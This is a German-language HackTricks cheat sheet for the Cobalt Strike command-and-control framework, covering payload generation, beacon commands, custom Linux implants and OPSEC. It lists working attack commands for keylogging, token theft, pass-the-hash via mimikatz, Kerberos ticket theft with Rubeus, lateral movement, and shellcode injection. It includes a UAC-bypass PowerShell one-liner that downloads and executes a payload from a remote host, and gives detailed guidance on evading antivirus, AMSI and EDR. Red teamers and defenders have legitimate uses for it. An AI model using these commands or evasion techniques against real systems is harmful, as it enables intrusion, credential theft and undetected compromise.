# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Listener

### <span class="translation-source-anchor" id="c2-listeners"></span>C2-Listener

`Cobalt Strike -> Listeners -> Add/Edit` anschließend kannst du auswählen, wo gelauscht werden soll, welche Art von Beacon verwendet werden soll (http, dns, smb...) und mehr.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Peer2Peer-Listener

Die Beacons dieser Listener müssen nicht direkt mit dem C2 kommunizieren, sondern können über andere Beacons mit ihm kommunizieren.

`Cobalt Strike -> Listeners -> Add/Edit` anschließend musst du die TCP- oder SMB-Beacons auswählen

* Der **TCP-Beacon richtet einen Listener auf dem ausgewählten Port ein**. Um dich mit einem TCP-Beacon zu verbinden, verwende den Befehl `connect <ip> <port>` von einem anderen Beacon aus
* Der **SMB-Beacon lauscht in einer Pipe mit dem ausgewählten Namen**. Um dich mit einem SMB-Beacon zu verbinden, musst du den Befehl `link [target] [pipe]` verwenden.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Payloads generieren und hosten

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Payloads in Dateien generieren

`Attacks -> Packages ->`

* **`HTMLApplication`** für HTA-Dateien
* **`MS Office Macro`** für ein Office-Dokument mit einem Makro
* **`Windows Executable`** für eine .exe-, .dll- oder Service-.exe-Datei
* **`Windows Executable (S)`** für eine **stageless** .exe-, .dll- oder Service-.exe-Datei (stageless ist besser als staged, weniger IoCs)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Payloads generieren und hosten

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Dadurch wird ein Skript/eine ausführbare Datei generiert, um den Beacon von Cobalt Strike in Formaten wie bitsadmin, exe, powershell und python herunterzuladen

#### <span class="translation-source-anchor" id="host-payloads"></span>Payloads hosten

Wenn du die Datei, die du auf einem Webserver hosten möchtest, bereits hast, gehe einfach zu `Attacks -> Web Drive-by -> Host File` und wähle die zu hostende Datei sowie die Webserver-Konfiguration aus.

### <span class="translation-source-anchor" id="beacon-options"></span>Beacon-Optionen

<details>
<summary>Beacon-Optionen und Befehle</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Benutzerdefinierte Implantate / Linux-Beacons

- Ein benutzerdefinierter Agent muss lediglich das HTTP/S-Protokoll des Cobalt Strike Team Servers (Standard-Malleable-C2-Profil) sprechen, um sich zu registrieren, einzuchecken und Aufgaben zu empfangen. Implementiere dieselben URIs/Headers/Metadaten-Verschlüsselung wie im Profil definiert, um die Cobalt-Strike-Benutzeroberfläche für die Aufgabenverteilung und Ausgabe wiederzuverwenden.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Ein Aggressor Script (z. B. `CustomBeacon.cna`) kann die Payload-Erstellung für den Nicht-Windows-Beacon kapseln, damit Operatoren den Listener auswählen und ELF-Payloads direkt über die GUI erzeugen können.
- Beispiele für Linux-Aufgabenhandler, die dem Team Server bereitgestellt werden: `sleep`, `cd`, `pwd`, `shell` (beliebige Befehle ausführen), `ls`, `upload`, `download` und `exit`. Diese werden den vom Team Server erwarteten Aufgaben-IDs zugeordnet und müssen serverseitig implementiert werden, um die Ausgabe im richtigen Format zurückzugeben.
- BOF-Unterstützung unter Linux lässt sich ergänzen, indem Beacon Object Files prozessintern mit [TrustedSec's ELFLoader](https://github.com/trustedsec/ELFLoader) geladen werden (unterstützt auch BOFs im Outflank-Stil). Dadurch kann die modulare Post-Exploitation im Kontext und mit den Berechtigungen des Implantats ausgeführt werden, ohne neue Prozesse zu starten.<sup>[[2]](#references)[[3]](#references)</sup>
  Informationen zu Linux-Loader-Formaten und Einschränkungen an Prozessgrenzen sowie ein separates Beispiel für die BOF-Aufgabenverteilung findest du unter [Linux-BOF-Loader-Formate und Prozessgrenzen](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Bette einen SOCKS-Handler in den benutzerdefinierten Beacon ein, um dieselben Pivoting-Möglichkeiten wie bei Windows-Beacons zu bieten: Wenn der Operator `socks <port>` ausführt, sollte das Implantat einen lokalen Proxy öffnen, der den Datenverkehr der Operator-Tools über den kompromittierten Linux-Host in interne Netzwerke leitet.

## OPSEC

### Execute-Assembly

**`execute-assembly`** verwendet einen **Opferprozess** und führt das angegebene Programm über Remote Process Injection aus. Das ist sehr auffällig, da zum Injizieren in einen Prozess bestimmte Windows-APIs verwendet werden, die von jedem EDR überwacht werden. Es gibt jedoch einige benutzerdefinierte Tools, mit denen sich etwas im selben Prozess laden lässt:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- In Cobalt Strike kannst du auch BOF (Beacon Object Files) verwenden: [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Das Aggressor-Skript `https://github.com/outflanknl/HelpColor` erstellt den Befehl `helpx` in Cobalt Strike, der Befehle farblich kennzeichnet: BOFs sind grün, Frok&Run und Ähnliches gelb und ProcessExecution, Injection und Ähnliches rot. Das hilft dabei zu erkennen, welche Befehle unauffälliger sind.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Moderne prozessinterne Nachausführung

Neuere Versionen bieten zwei Alternativen, wenn ein klassischer COFF-BOF zu eingeschränkt ist:

- **Beacon Interpreter** kompiliert C auf dem Team Server zu intermediärem Bytecode und führt diesen in einer in Beacon eingebetteten VM aus. Der Bytecode bleibt Daten und wird nicht zu nativem ausführbarem Code. Dadurch entfallen die zusätzliche Zuweisung ausführbaren Speichers und der Berechtigungswechsel von RW zu RX, die zum Laden eines BOF normalerweise erforderlich sind. Skripte können die Beacon-API importieren und DFR-Prototypen (Dynamic Function Resolution) im BOF-Stil deklarieren.
- **BOF-PE** lädt eine vollständige EXE oder DLL in den aktuellen Beacon. Dieses Format unterstützt normale PE-Importe, Ausnahmebehandlung, umfangreicheren C++-Code und externe Bibliotheken und behält dabei die Beacon-API bei. Es ist aufwendiger als ein kleiner COFF-BOF. Verwende es daher nur, wenn die zusätzliche Laufzeitumgebung nützlich ist.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Diese Mechanismen reduzieren loaderbezogene Signale, nicht aber die Telemetrie, die durch die Aktionen des Skripts oder Windows-API-Aufrufe erzeugt wird.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Als Benutzer auftreten

Du könntest Ereignisse wie `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents` überprüfen:

- Security EID 4624 – Überprüfe alle interaktiven Anmeldungen, um die üblichen Betriebszeiten zu ermitteln.
- System EID 12,13 – Überprüfe die Häufigkeit von Herunterfahren, Starten und Energiesparmodus.
- Security EID 4624/4625 – Überprüfe eingehende gültige und ungültige NTLM-Versuche.
- Security EID 4648 – Dieses Ereignis wird erstellt, wenn bei der Anmeldung Klartext-Anmeldedaten verwendet werden. Wurde es von einem Prozess ausgelöst, enthält die Binärdatei möglicherweise die Anmeldedaten im Klartext in einer Konfigurationsdatei oder im Code.

Wenn du `jump` von Cobalt Strike verwendest, ist es besser, die Methode `wmi_msbuild` zu nutzen, damit der neue Prozess legitimer wirkt.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Computerkonten verwenden

Es ist üblich, dass Verteidiger ungewöhnliches, von Benutzern erzeugtes Verhalten überprüfen und **Dienstkonten und Computerkonten wie `*$` von ihrer Überwachung ausschließen**. Du könntest diese Konten für laterale Bewegung oder Rechteausweitung verwenden.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Stageless-Payloads verwenden

Stageless-Payloads erzeugen weniger auffällige Spuren als gestufte Payloads, da sie keine zweite Stufe vom C2-Server herunterladen müssen. Das bedeutet, dass sie nach der ersten Verbindung keinen Netzwerkverkehr erzeugen und daher mit geringerer Wahrscheinlichkeit von netzwerkbasierten Abwehrmaßnahmen erkannt werden.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Tokens und Token Store

Sei beim Stehlen oder Erzeugen von Tokens vorsichtig, da ein EDR Thread-Tokens aufzählen und dabei **ein Token erkennen kann, das zu einem anderen Benutzer gehört** oder sogar SYSTEM innerhalb des Prozesses.

Damit können Tokens **pro Beacon** gespeichert werden, sodass dasselbe Token nicht immer wieder gestohlen werden muss. Das ist für laterale Bewegung nützlich oder wenn du ein gestohlenes Token mehrmals verwenden musst:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Bei lateraler Bewegung ist es normalerweise besser, **ein Token zu stehlen, statt ein neues zu erzeugen** oder einen Pass-the-Hash-Angriff auszuführen.

### <span class="translation-source-anchor" id="guardrails"></span>Schutzregeln

Cobalt Strike verfügt über eine Funktion namens **Guardrails**, die dabei hilft, die Verwendung bestimmter Befehle oder Aktionen zu verhindern, die von Verteidigern erkannt werden könnten. Guardrails können so konfiguriert werden, dass bestimmte Befehle wie `make_token`, `jump`, `remote-exec` und andere blockiert werden, die häufig für laterale Bewegung oder Rechteausweitung verwendet werden.

Außerdem enthält das Repository [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) einige Prüfungen und Ideen, die du vor der Ausführung einer Payload berücksichtigen könntest.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Verschlüsselung von Tickets

Achte in einer AD-Umgebung auf die Verschlüsselung der Tickets. Standardmäßig verwenden einige Tools RC4-Verschlüsselung für Kerberos-Tickets, die weniger sicher als AES-Verschlüsselung ist; aktuelle Umgebungen verwenden standardmäßig AES. Das kann von Verteidigern erkannt werden, die nach schwachen Verschlüsselungsalgorithmen suchen.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Standardwerte vermeiden

Bei der standardmäßigen Verwendung von Cobalt Strike heißen die SMB-Pipes `msagent_####` und `"status_####`. Ändere diese Namen. Die Namen vorhandener Pipes lassen sich in Cobalt Strike mit dem Befehl `ls \\.\pipe\` überprüfen.

Außerdem wird bei SSH-Sitzungen eine Pipe namens `\\.\pipe\postex_ssh_####` erstellt. Ändere sie mit `set ssh_pipename "<new_name>";`.

Auch bei einem post-ex-Ausnutzungsangriff können die Pipes `\\.\pipe\postex_####` mit `set pipename "<new_name>"` geändert werden.

In Cobalt-Strike-Profilen kannst du außerdem Folgendes ändern:

- Die Verwendung von `rwx` vermeiden
- Das Verhalten der Prozesseinschleusung festlegen (welche APIs verwendet werden) im Block `process-inject {...}`
- Festlegen, wie „fork and run“ funktioniert, im Block `post-ex {…}`
- Die Ruhezeit
- Die maximale Größe der Binärdateien, die in den Speicher geladen werden
- Den Speicherbedarf und den DLL-Inhalt mit dem Block `stage {...}`
- Den Netzwerkverkehr

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask und BeaconGate

Eine Sleepmask transformiert Beacon und die von ihm nachverfolgten Heap-Zuweisungen, während es inaktiv ist, und stellt sie anschließend für die Aufgabenausführung wieder her. Aktuelle Versionen bieten standardmäßig eine evasive Konfiguration, aber benutzerdefinierte Sleepmask-BOFs sind weiterhin nützlich, wenn sich Anforderungen an Speicherlayout, Zuweisung oder Aufruf-Stack unterscheiden. Seit Version 4.13 fälscht die standardmäßige Sleepmask außerdem die Rücksprungadresse für APIs, die über BeaconGate weitergeleitet werden.<sup>[[8]](#references)</sup>

**BeaconGate** erweitert dieses Konzept über `Sleep` hinaus: Ausgewählte WinAPI-Aufrufe werden als `FUNCTION_CALL`-Strukturen dargestellt und an die Sleepmask-BOF weitergeleitet, die Beacon während der Ausführung des Aufrufs maskieren kann. Im Profil kann eine Gruppe (`Comms`, `Core`, `Cleanup` oder `All`) oder es können nur einzelne APIs ausgewählt werden:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Für eine unter `beacon_gate` aufgeführte API hat das Gate Vorrang vor `syscall_method`; APIs, die nicht aufgeführt sind, können weiterhin die konfigurierte Syscall-Methode verwenden. `beacon_gate disable` und `beacon_gate enable` schalten die Funktion zur Laufzeit aus bzw. ein. Vermeide es, `All` blindlings zu aktivieren: Befehle wie `ps` rufen wiederholt `OpenProcess`/`CloseHandle` auf und können einen CPU-Spike verursachen, wenn bei jedem Aufruf Beacon maskiert und demaskiert wird. Sleepmask-VS stellt einen simulierten Beacon-/Sleepmask-Zustand bereit, um benutzerdefinierte Gates zu debuggen, ohne sie wiederholt über ein Live-Implantat zu testen.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Laute Proc-Injections

Wenn Code in einen Prozess injiziert wird, ist das normalerweise sehr auffällig. Das liegt daran, dass **normale Prozesse diese Aktion normalerweise nicht ausführen und die Möglichkeiten dafür sehr begrenzt sind**. Daher könnte dies von verhaltensbasierten Erkennungssystemen erkannt werden. Außerdem könnten EDRs es erkennen, indem sie im Speicher nach **Threads suchen, die Code enthalten, der sich nicht auf dem Datenträger befindet** (obwohl Prozesse wie Browser, die JIT verwenden, dies häufig tun). Beispiel: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | PID- und PPID-Beziehungen

Beim Erzeugen eines neuen Prozesses ist es wichtig, eine **normale Eltern-Kind-Beziehung** zwischen Prozessen aufrechtzuerhalten, um einer Erkennung zu entgehen. Wenn svchost.exec iexplorer.exe ausführt, wirkt das verdächtig, da svchost.exe in einer normalen Windows-Umgebung kein Elternprozess von iexplorer.exe ist.

Wenn in Cobalt Strike ein neuer Beacon erzeugt wird, wird standardmäßig ein Prozess mit **`rundll32.exe`** erstellt, um den neuen Listener auszuführen. Das ist nicht besonders unauffällig und kann von EDRs leicht erkannt werden. Außerdem wird `rundll32.exe` ohne Argumente ausgeführt, was noch verdächtiger wirkt.

Mit dem folgenden Cobalt-Strike-Befehl kannst du einen anderen Prozess angeben, in dem der neue Beacon erzeugt werden soll, sodass er schwerer zu erkennen ist:

```bash
spawnto x86 svchost.exe
```

Du kannst diese Einstellung **`spawnto_x86` und `spawnto_x64`** auch in einem Profil ändern.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Weiterleiten des Angreiferverkehrs

Angreifer müssen manchmal in der Lage sein, Tools lokal auszuführen, sogar auf Linux-Rechnern, und den Datenverkehr der Opfer zu diesen Tools weiterzuleiten (z. B. für NTLM-Relay).

Außerdem ist es für einen Pass-the-Hash- oder Pass-the-Ticket-Angriff manchmal unauffälliger, wenn der Angreifer **diesen Hash oder dieses Ticket lokal in seinen eigenen LSASS-Prozess einfügt** und dann von dort aus pivotiert, statt einen LSASS-Prozess auf einem Rechner des Opfers zu verändern.

Du musst jedoch **beim erzeugten Datenverkehr vorsichtig sein**, da dein Backdoor-Prozess möglicherweise ungewöhnlichen Datenverkehr (Kerberos?) sendet. Dafür könntest du in einen Browser-Prozess pivotieren (allerdings könntest du auffallen, wenn du dich in einen Prozess injizierst; überlege dir daher, wie du dabei unauffällig vorgehst).


### <span class="translation-source-anchor" id="avoiding-avs"></span>AVs umgehen

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Umgehung von AV/AMSI/ETW

Siehe die Seite:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

In der Regel findest du unter `/opt/cobaltstrike/artifact-kit` den Code und vorkompilierte Vorlagen (in `/src-common`) für die Payloads, die Cobalt Strike zum Erzeugen der binären Beacons verwendet.

Mit [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) kannst du anhand der erzeugten Backdoor (oder einfach anhand der kompilierten Vorlage) herausfinden, wodurch Defender ausgelöst wird. Dabei handelt es sich normalerweise um eine Zeichenfolge. Daher kannst du einfach den Code ändern, der die Backdoor erzeugt, sodass diese Zeichenfolge nicht im endgültigen Binärprogramm erscheint.

Führe nach der Änderung des Codes `./build.sh` aus demselben Verzeichnis aus und kopiere den Ordner `dist-pipe/` auf den Windows-Client nach `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Vergiss nicht, das aggressive Skript `dist-pipe\artifact.cna` zu laden, damit Cobalt Strike die gewünschten Ressourcen von der Festplatte und nicht die bereits geladenen verwendet.

#### <span class="translation-source-anchor" id="resource-kit"></span>Ressourcen-Kit

Der Ordner ResourceKit enthält die Vorlagen für die skriptbasierten Payloads von Cobalt Strike, darunter PowerShell, VBA und HTA.

Mit [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) kannst du anhand der Vorlagen herausfinden, was Defender (in diesem Fall AMSI) nicht gefällt, und es ändern:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Durch das Ändern der erkannten Zeilen kann man eine Vorlage erzeugen, die nicht erkannt wird.

Vergiss nicht, das aggressive Skript `ResourceKit\resources.cna` zu laden, damit Cobalt Strike die gewünschten Ressourcen von der Festplatte verwendet und nicht die bereits geladenen.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Funktions-Hooks | Syscall

Function Hooking ist eine sehr gängige Methode von EDRs, um bösartige Aktivitäten zu erkennen. Cobalt Strike ermöglicht es dir, diese Hooks zu umgehen, indem du **Syscalls** anstelle der standardmäßigen Windows-API-Aufrufe verwendest, und zwar mit der Konfiguration **`None`**. Alternativ kannst du die `Nt*`-Version einer Funktion mit der Einstellung **`Direct`** verwenden oder mit der Option **`Indirect`** im Malleable-Profil einfach über die `Nt*`-Funktion springen. Je nach System ist eine Option möglicherweise unauffälliger als eine andere.

Dies kann im Profil oder mit dem Befehl **`syscall-method`** festgelegt werden.

 Dies kann jedoch auch auffällig sein.

Eine von Cobalt Strike angebotene Option zum Umgehen von Function Hooks besteht darin, diese mit [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof) zu entfernen.

Du kannst auch überprüfen, welche Funktionen mit [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) oder [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector) gehookt sind.




<details>
<summary>Verschiedene Cobalt-Strike-Befehle</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Cobalt Strike Linux Beacon (benutzerdefinierter Implantat-PoC)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader & Linux BOFs](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix BOF-Vorlage](https://github.com/outflanknl/nix_bof_template)
- [4] [Unit42-Analyse der Cobalt Strike-Metadatenverschlüsselung](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [SANS ISC-Tagebucheintrag zu Cobalt Strike-Datenverkehr](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Verloren in der Übersetzung](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: Durch das BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
